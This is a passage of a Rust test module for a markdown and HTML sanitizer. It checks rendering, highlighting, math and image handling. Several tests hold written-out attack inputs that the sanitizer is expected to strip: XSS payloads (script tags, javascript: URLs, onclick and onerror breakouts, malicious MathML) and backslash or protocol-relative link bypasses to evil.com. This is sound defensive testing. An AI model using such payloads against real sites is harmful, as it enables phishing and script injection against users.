        let rendered = render_article_document(
            md,
            &ArticleRenderOptions {
                title: None,
                highlights: &highlights,
                allow_images: true,
            },
        );
        assert!(!rendered.html.contains("<script"), "{}", rendered.html);
        assert!(!tag_contains(&rendered.html, "onclick"), "{}", rendered.html);
        assert!(!tag_contains(&rendered.html, "onmouseover"), "{}", rendered.html);
        assert!(
            rendered.html.contains(r#"<mark class="nb-hl nb-hl-gold" data-hl-id="good_1">clean phrase</mark>"#),
            "{}",
            rendered.html
        );
    }

    #[test]
    fn sanitize_blocks_nsite_internal_links_and_rewrites_images_safely() {
        let md = concat!(
            "[escape](/__nsite__/s-0123456789abcdef0123456789abcdef/index.html) ",
            "[encoded](/%5f%5fnsite%5f%5f/s-0123456789abcdef0123456789abcdef/index.html) ",
            "[abs](https://nostr.blue/__nsite__/s-0123456789abcdef0123456789abcdef/) ",
            "[ok](/wiki/nsite)\n\n",
            "![shot](./assets/shot.png)\n\n",
            "Prose literal: src=\"./not-an-img.png\"\n"
        );
        let html = render_markdown_with_image_base(
            md,
            Some("https://raw.githubusercontent.com/owner/repo/main/"),
        );
        assert!(!html.contains("__nsite__"), "nsite href must be stripped: {html}");
        assert!(html.contains(r#"href="/wiki/nsite""#), "legit wiki link kept: {html}");
        assert!(
            html.contains(r#"src="https://raw.githubusercontent.com/owner/repo/main/assets/shot.png""#),
            "relative img rewritten inside ammonia: {html}"
        );
        assert!(
            html.contains(r#"Prose literal: src="./not-an-img.png""#),
            "prose text must never be mutated: {html}"
        );

        // Adversarial image_base containing quote/tag breakout must be ignored cleanly.
        let xss = render_markdown_with_image_base(
            "![x](./a.png)",
            Some("https://raw.githubusercontent.com/o/r/main\" onerror=\"alert(1)/"),
        );
        assert!(!tag_contains(&xss, "onerror"), "xss breakout must be impossible: {xss}");
    }

    #[test]
    fn render_markdown_renders_recipe_resource_links_emphasis_and_strips_xss() {
        let md = concat!(
            "[The original recipe at cooking.nytimes.com](https://cooking.nytimes.com/recipes/1020659)\n\n",
            "*[More recipes from Monday, December 21](https://brainstorm.world/e/naddr1qvzqqqr4qupzpcnkzrj8q98qm0uzyhpn6kmre3sflqvkr0mcxyez6v33ydjkq6t3d9hkudmnjha)*\n\n",
            "Bare link: https://example.org/long/path/naddr1qqxnzd3cxqmrzv3exgmr2wfeqgs00000000000000000000000000000000000000000000000000000000\n\n",
            "[bad](javascript:alert(1)) <script>alert(2)</script>"
        );
        let html = render_markdown(md);
        assert!(
            html.contains(r#"href="https://cooking.nytimes.com/recipes/1020659""#),
            "standard link missing: {html}"
        );
        assert!(
            html.contains("<em><a ")
                && html.contains(
                    r#"href="https://brainstorm.world/e/naddr1qvzqqqr4qupzpcnkzrj8q98qm0uzyhpn6kmre3sflqvkr0mcxyez6v33ydjkq6t3d9hkudmnjha""#
                )
                && html.contains(">More recipes from Monday, December 21</a></em>"),
            "italic link missing: {html}"
        );
        assert!(
            html.contains(r#"href="https://example.org/long/path/naddr1qqxnzd3cxqmrzv3exgmr2wfeqgs00000000000000000000000000000000000000000000000000000000""#),
            "bare URL autolink missing: {html}"
        );
        assert!(html.contains(r#"target="_blank""#), "external link target missing: {html}");
        assert!(html.contains(r#"rel="noopener noreferrer""#), "rel missing: {html}");
        assert!(!html.contains("javascript:"), "javascript scheme leaked: {html}");
        assert!(!html.contains("<script"), "script tag leaked: {html}");
    }

    #[test]
    fn sanitize_blocks_protocol_relative_and_nsite_backslash_bypasses() {
        let payloads = [
            r#"<a href=" //evil.com/phish">space-proto-rel</a>"#,
            "<a href=\"\t//evil.com/phish\">tab-proto-rel</a>",
            r#"<a href="/\evil.com/phish">slash-backslash</a>"#,
            r#"<a href="\/evil.com/phish">backslash-slash</a>"#,
            r#"<a href="\evil.com/phish">leading-backslash</a>"#,
            r#"<a href="\\evil.com/phish">double-backslash</a>"#,
            r#"<img src=" //evil.com/pixel.png">"#,
            r#"<img src="/\evil.com/pixel.png">"#,
            r#"<img src="\evil.com/pixel.png">"#,
            r#"<a href="/__nsite__/..\evil">nsite-backslash-rel</a>"#,
            r#"<a href="https://nostr.blue\__nsite__\s-123/index.html">nsite-backslash-abs</a>"#,
            r#"<a href="https://nostr.blue/%5c__nsite__/s-123">nsite-pct-backslash</a>"#,
            r#"<a href="https://nostr.blue/foo/../__nsite__">nsite-traversal-abs</a>"#,
        ];
        for payload in payloads {
            let cleaned = sanitize_html(payload);
            assert!(
                !cleaned.contains("href=") && !cleaned.contains("src="),
                "bypass survived in `{cleaned}` for payload `{payload}`"
            );
        }

        // Legitimate links remain intact.
        let safe = sanitize_html(r#"<a href="https://example.com/ok">ok</a> <a href="/wiki/nsite">wiki</a>"#);
        assert!(safe.contains(r#"href="https://example.com/ok""#), "{safe}");
        assert!(safe.contains(r#"href="/wiki/nsite""#), "{safe}");
    }

    #[test]
    fn markdown_renders_latex_mathml_and_strips_unsafe_math_attributes() {
        let md = "Costs $10 and $20, while $E = mc^2$ and:\n\n$$\n\\frac{a}{b}\n$$";
        let doc = render_article_document(md, &ArticleRenderOptions::default());
        assert!(doc.html.contains("Costs $10 and $20"), "currency corrupted: {}", doc.html);
        assert!(doc.html.contains("<math display=\"inline\">"), "inline math missing: {}", doc.html);
        assert!(doc.html.contains("<math display=\"block\">"), "block math missing: {}", doc.html);
        assert!(doc.html.contains("<mfrac>"), "fraction missing: {}", doc.html);

        let evil_math = r#"<math display="inline" href="javascript:alert(1)" xlink:href="javascript:alert(2)" style="color:red" onclick="alert(3)"><mi mathvariant="normal" onclick="alert(4)">x</mi><annotation-xml encoding="text/html"><script>alert(5)</script></annotation-xml></math>"#;
        let cleaned = sanitize_html(evil_math);
        let lc = cleaned.to_ascii_lowercase();
        assert!(lc.contains("<math display=\"inline\">"), "got: {cleaned}");
        assert!(!lc.contains("href="), "href leaked: {cleaned}");
        assert!(!lc.contains("xlink:href"), "xlink:href leaked: {cleaned}");
        assert!(!lc.contains("style="), "style leaked: {cleaned}");
        assert!(!lc.contains("onclick"), "onclick leaked: {cleaned}");
        assert!(!lc.contains("<script"), "script leaked: {cleaned}");
        assert!(!lc.contains("annotation-xml"), "annotation-xml leaked: {cleaned}");
    }

    #[test]
    fn w2_p1_24_markdown_coalesce_mermaid_and_highlights_scale_linearly() {
        // 10,000 adjacent Text events coalesce into one Event::Text in O(N).
        let events = coalesce_text_events(
            (0..10_000).map(|_| Event::Text(CowStr::Borrowed("!"))),
        );
        assert_eq!(events.len(), 1);
        match &events[0] {
            Event::Text(s) => assert_eq!(s.len(), 10_000),
            other => panic!("expected coalesced text, got {other:?}"),
        }

        // Many mermaid blocks convert in a single forward pass.
        let mermaid_html =
            "<pre><code class=\"language-mermaid\">graph TD; A-->B</code></pre>".repeat(500);
        let converted = convert_mermaid_blocks(&mermaid_html);
        assert!(!converted.contains("language-mermaid"));
        assert_eq!(converted.matches("<div class=\"mermaid\">").count(), 500);

        // Many repeated highlight matches resolve in O(M log M).
        let text = "abcd ".repeat(2_000);
        let hl = ArticleHighlightSpan {
            id: "hl1".to_string(),
            quote: "abcd".to_string(),
            color_id: "gold".to_string(),
        };
        let rendered = apply_highlights_to_plain_text(&text, &[&hl]).expect("highlighted");
        assert_eq!(rendered.matches("<mark ").count(), 2_000);
    }

    #[test]
    fn nested_markdown_image_does_not_leak_tail_alt_text() {
        let md = "Before ![outer ![inner](https://example.com/2.png) tail](https://example.com/1.png) after.";
        let allowed = render_article_document(md, &ArticleRenderOptions::default());
        assert_eq!(allowed.images.len(), 1);
        assert_eq!(allowed.images[0].src, "https://example.com/1.png");
        assert_eq!(allowed.images[0].alt, "outer inner tail");
        assert!(
            !allowed.html.contains("> tail") && !allowed.html.contains(">tail"),
            "nested image tail leaked into body HTML: {}",
            allowed.html
        );
        assert!(allowed.html.contains("Before") && allowed.html.contains("after."));

        let disallowed = render_article_document(
            md,
            &ArticleRenderOptions {
                allow_images: false,
                ..Default::default()
            },
        );
        assert!(disallowed.images.is_empty());
        assert!(!disallowed.html.contains("outer"), "{}", disallowed.html);
        assert!(!disallowed.html.contains("inner"), "{}", disallowed.html);
        assert!(!disallowed.html.contains("tail"), "{}", disallowed.html);
        assert!(disallowed.html.contains("Before") && disallowed.html.contains("after."));

        let unsafe_outer =
            "Before ![outer ![inner](https://example.com/2.png) tail](javascript:alert(1)) after.";
        let stripped = render_article_document(unsafe_outer, &ArticleRenderOptions::default());
        assert!(stripped.images.is_empty());
        assert!(!stripped.html.contains("tail"), "{}", stripped.html);
        assert!(!stripped.html.contains("javascript:"), "{}", stripped.html);
    }
}
